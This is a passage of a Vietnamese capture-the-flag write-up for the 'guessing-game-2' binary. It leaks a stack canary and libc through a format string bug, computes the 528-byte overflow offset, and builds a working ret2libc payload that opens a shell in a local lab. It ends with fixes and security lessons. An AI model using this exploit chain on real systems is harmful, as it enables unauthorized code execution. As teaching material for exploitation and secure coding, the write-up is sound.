- `0003e5b0`, `0004f8e0`: offset (vị trí trong file libc) của `exit` và `system`. Cột `FUNC` = là hàm; `GLOBAL`/`WEAK` chỉ ảnh hưởng tới cách linker ưu tiên override, không ảnh hưởng gì tới giá trị offset.

```bash
tophuongdat@DESKTOP-AJJM6D1:~/software_labs$ strings -a -t x libc.so.6 | grep "/bin/sh"
1bcde8 /bin/sh
```

- `strings -t x`: quét toàn bộ chuỗi in được trong file, in kèm offset hex. `"/bin/sh"` không phải symbol (không phải hàm/biến có tên), chỉ là **dữ liệu chuỗi thô** glibc giữ sẵn trong `.rodata` để dùng nội bộ — nên không nằm trong bảng symbol, phải dò bằng `strings`.

### Kết luận

```python
OFFSET_SYS   = 0x4f8e0
OFFSET_EXIT  = 0x3e5b0
OFFSET_BINSH = 0x1bcde8

func_system = libc_base + OFFSET_SYS
func_exit   = libc_base + OFFSET_EXIT
binsh       = libc_base + OFFSET_BINSH
```

![Sơ đồ cộng offset từ cùng một libc_base](./report.assets/image-10.png)

*Nói dễ hiểu: giống như biết địa chỉ đầu con đường (`libc_base`), chỉ cần cộng thêm khoảng cách cố định từ đầu đường là tìm đúng nhà của `system`, `exit` và `"/bin/sh"`.*

---

## PHA 8 — XÁC ĐỊNH OFFSET TRÀN BỘ ĐỆM TỚI RETURN ADDRESS

### Đặt vấn đề

Để ghi đè chính xác return address của `win()` bằng `func_system`, cần biết **chính xác** cần tràn bao nhiêu byte trước khi chạm return address. Công thức "chuẩn" hay thấy (`BUFSIZE + 4 canary + 4 saved-EBP`) **có thể sai** nếu trình biên dịch chèn thêm gì đó — cần kiểm tra bằng thực nghiệm, không đoán.

### Phân tích

<details open>
<summary>Disassembly phần prologue/epilogue của <code>win()</code></summary>

```asm
0804931e <win>:
 804931e: push   ebp
 804931f: mov    ebp,esp
 8049321: push   ebx                  ; Trình biên dịch cất thêm thanh ghi ebx lên stack
 8049322: sub    esp,0x214
 ...
 8049333: mov    eax,gs:0x14
 8049339: mov    DWORD PTR [ebp-0xc],eax   ; canary tai [ebp-0xc]
 ...
 8049353: lea    eax,[ebp-0x20c]            ; buffer 'winner' tai [ebp-0x20c]
 ...
 8049399: mov    eax,DWORD PTR [ebp-0xc]
 804939c: sub    eax,DWORD PTR gs:0x14
 80493a3: je     80493aa
 80493a5: call   8049450 <__stack_chk_fail_local>
 80493aa: mov    ebx,DWORD PTR [ebp-0x4]    ; khoi phuc saved ebx tai [ebp-0x4]
 80493ad: leave
 80493ae: ret
```

</details>

Vì hàm có `push ebx`, layout stack thật là:

| Vùng | Vị trí theo `ebp` | Vị trí tính từ đầu `winner` | Kích thước |
| --- | --- | --- | --- |
| buffer `winner` | `ebp - 0x20c` → `ebp - 0x00d` | `0 .. 511` | 512 byte |
| canary | `ebp - 0x0c` → `ebp - 0x09` | `512 .. 515` | 4 byte |
| padding (trình biên dịch chèn) | `ebp - 0x08` → `ebp - 0x05` | `516 .. 519` | 4 byte |
| saved `ebx` | `ebp - 0x04` → `ebp - 0x01` | `520 .. 523` | 4 byte |
| saved `ebp` | `ebp + 0x00` → `ebp + 0x03` | `524 .. 527` | 4 byte |
| **return address** | **`ebp + 0x04` → `ebp + 0x07`** | **`528 .. 531`** | **4 byte ← mục tiêu ghi đè** |

→ Tổng offset tới return address = **528 byte**, **không phải 520** như công thức "chuẩn".

#### Hình dung trực quan

![Sơ đồ layout stack hàm win()](./report.assets/image-6.png)

Khi `win()` chạy lệnh `ret`, CPU "lấy" đúng 4 byte tại vị trí `RETURN ADDR` và nhảy tới đó — nếu ta đã ghi `func_system` vào đúng ô này, CPU sẽ nhảy thẳng vào hàm `system()` của libc, với 2 ô ngay sau nó được `system()` hiểu đúng theo quy ước gọi hàm x86 (xem sơ đồ payload cuối cùng ở PHA 9).

> [!WARNING]
> **Vì sao không thể đoán theo công thức `512 + 4 + 4 = 520`?**
> Lần thử đầu với offset `520` đã bị lệch đúng 8 byte: `func_system` đè vào `saved ebx`, `func_exit` đè vào `saved ebp`, còn chuỗi `"/bin/sh"` (`binsh`) lại rơi trúng ô `return address` → chương trình `SIGSEGV` ngay khi `win()` thực hiện `ret`. Đo lại bằng `objdump` mới thấy đủ `padding` + `saved ebx` nên offset thật phải là `528`.

### Kết luận

```python
BUFSIZE        = 512
PADDING_TO_RET = 528   # buffer(512) + canary(4) + gap(4) + saved_ebx(4) + saved_ebp(4)
```

---

## PHA 9 — RÁP PAYLOAD, THỰC THI VÀ KIỂM CHỨNG CUỐI CÙNG

### Đặt vấn đề

Tổng hợp mọi dữ liệu đã leak và tính được (canary, `func_system`, `func_exit`, `binsh`, offset 528) thành 1 payload tràn bộ đệm hoàn chỉnh.

### Phân tích

Thông thường trên x86, khi gọi một hàm bằng lệnh `call`, CPU sẽ tự động đẩy return address lên stack trước khi nhảy vào hàm. Bên trong hàm đó, nó luôn mặc định:

- `[ebp + 4]` là **return address** (nơi quay về sau khi chạy xong).
- `[ebp + 8]` là **tham số thứ nhất**.

Tuy nhiên, trong bài này ta **không gọi `system()` bằng `call`** mà nhảy thẳng vào nó qua lệnh `ret` của `win()` — nên **không có bước tự đẩy return address**. Để `system("/bin/sh")` vẫn chạy trơn tru và không bị crash khi kết thúc, ta phải **tự xếp sẵn 2 ô ngay sau `func_system`** để giả lập lại đúng khung stack như thể `system()` vừa được gọi bình thường:

- Ô ngay sau `func_system` (sẽ là `[ebp + 4]` của `system`) → đặt `exit()` làm return address giả, để chương trình thoát sạch.
- Ô kế tiếp (sẽ là `[ebp + 8]` của `system`) → đặt `"/bin/sh"` làm tham số thứ nhất cho `system()`.

Do đó, payload phải được xếp theo đúng thứ tự:

```python
payload  = b'A' * BUFSIZE        # dem buffer
payload += p32(canary)           # canary dung -> qua duoc kiem tra __stack_chk_fail
payload += b'C' * 4              # padding (khong quan trong gia tri)
payload += b'D' * 4              # saved ebx (khong quan trong gia tri)
payload += b'E' * 4              # saved ebp (khong quan trong gia tri)
payload += p32(func_system)      # [return address cua win()]  -> nhay vao system()
payload += p32(func_exit)        # [return address cua system()] -> thoat sach, khong crash
payload += p32(binsh)            # [tham so dau cua system()] -> "/bin/sh"
```

- `func_system` thế chỗ return address của `win()` → khi `win()` `ret`, CPU nhảy thẳng vào `system()`.
- `func_exit` nằm ngay sau, đóng vai trò "return address" mà `system()` sẽ `ret` về sau khi chạy xong → thoát chương trình sạch sẽ thay vì crash.
- `binsh` là tham số đầu tiên `system()` đọc từ stack → `system("/bin/sh")`.

![Sơ đồ cấu trúc payload ret2libc](./report.assets/image-8.png)

### Kết luận

Toàn bộ chain khai thác (file hoàn chỉnh: [`exploit.py`](./exploit.py)):

1. Gửi `-2623` → vào `win()` lần 1, gửi `%135$x` để leak **Canary**.
2. Gửi lại `-2623` → vào `win()` lần 2, gửi `p32(GOT_RAND) + b"%7$s"` để leak địa chỉ `rand()` rồi tính `libc_base`.
3. Tính `func_system`, `func_exit`, `binsh` từ `libc_base` + offset tĩnh.
4. Gửi lại `-2623` → vào `win()` lần 3, gửi payload tràn bộ đệm `528 + 12` byte để gọi `system("/bin/sh")` và thoát bằng `exit()`.

### Kiểm chứng

Chạy trực tiếp `exploit.py` với bộ thư viện đi kèm bài (`guessing-game-2-ld-linux.so.2` + `libc.so.6`). *(Log đã lược bỏ phần `[DEBUG]` và checksec của `pwntools` để dễ đọc.)*

```text
$ source .venv/bin/activate
(.venv) $ python3 exploit.py
[+] Starting local process './guessing-game-2-ld-linux.so.2': pid 22729
[+] Leaked Canary: 0x14e87100
[+] libc_base = 0xf7d61000
[*] system  = 0xf7db08e0
[*] exit    = 0xf7d9f5b0
[*] /bin/sh = 0xf7f1dde8
[+] Payload ret2libc da gui, dang mo shell...
[*] Switching to interactive mode
Congrats: AAAA... (đã rút gọn)

$ whoami
tophuongdat
$ id
uid=1000(tophuongdat) gid=1000(tophuongdat) groups=1000(tophuongdat),4(adm),24(cdrom),27(sudo),30(dip),46(plugdev),100(users)
$ pwd
/home/tophuongdat/software_labs
```

**⇒ KHAI THÁC THÀNH CÔNG**

---

## TỔNG KẾT CHUỖI LỖI

| \# | Lỗi | Vị trí | Vai trò trong chain |
| --- | --- | --- | --- |
| 1 | Logic bug (`return rand;` thiếu `()`) | `get_random()` | Khiến số cần đoán tất định (`-2623`), mở cửa vào `win()` |
| 2 | Format String | `printf(winner)` | Leak Stack Canary (`%135$x`) + leak địa chỉ libc qua GOT (`%7$s`) |
| 3 | Buffer Overflow | `gets(winner)` | Ghi đè return address, dựng payload ret2libc |

Thiết kế `while(1)` trong `main()` là điều kiện cho phép tách lỗi #2 (do thám) và lỗi #3 (tấn công) thành các lần gọi `win()` riêng biệt trong cùng 1 tiến trình, mà không mất giá trị đã leak.

---

## BÀI HỌC BẢO MẬT & CÁCH VÁ

| \# | Lỗi | Cách vá | Tác dụng |
| --- | --- | --- | --- |
| 1 | `return rand;` | Sửa thành `return rand();` *(nên gọi thêm `srand()` để sinh seed khác nhau mỗi lần chạy)* | Không còn trả về địa chỉ cố định của `rand`, chặn cách đoán thẳng `-2623`. |
| 2 | `printf(winner);` | Sửa thành `printf("%s", winner);` | `winner` chỉ được in như chuỗi thường, không thể dùng `%x`/`%s` để leak Canary hay `libc`. |
| 3 | `gets(winner);` | Sửa thành `fgets(winner, BUFSIZE, stdin);` | Giới hạn đúng số byte đọc vào, không cho tràn tới Canary và return address. |

**Bài học rút ra:**

- Một lỗ hổng đơn lẻ thường chưa đủ để chiếm quyền điều khiển, nhưng khi nhiều lỗi đứng cạnh nhau sẽ tạo thành chuỗi khai thác hoàn chỉnh. Chỉ cần chặn **một mắt xích** (ví dụ vá lỗi #2 để không leak được Canary và `libc`) là cả chuỗi tấn công này sẽ sụp đổ.
- Các cơ chế bảo vệ như **NX, Canary, Full RELRO, ASLR** vẫn luôn cần bật — chúng không thay thế được việc viết code an toàn, nhưng giúp tăng đáng kể độ khó khi có lỗi xảy ra.
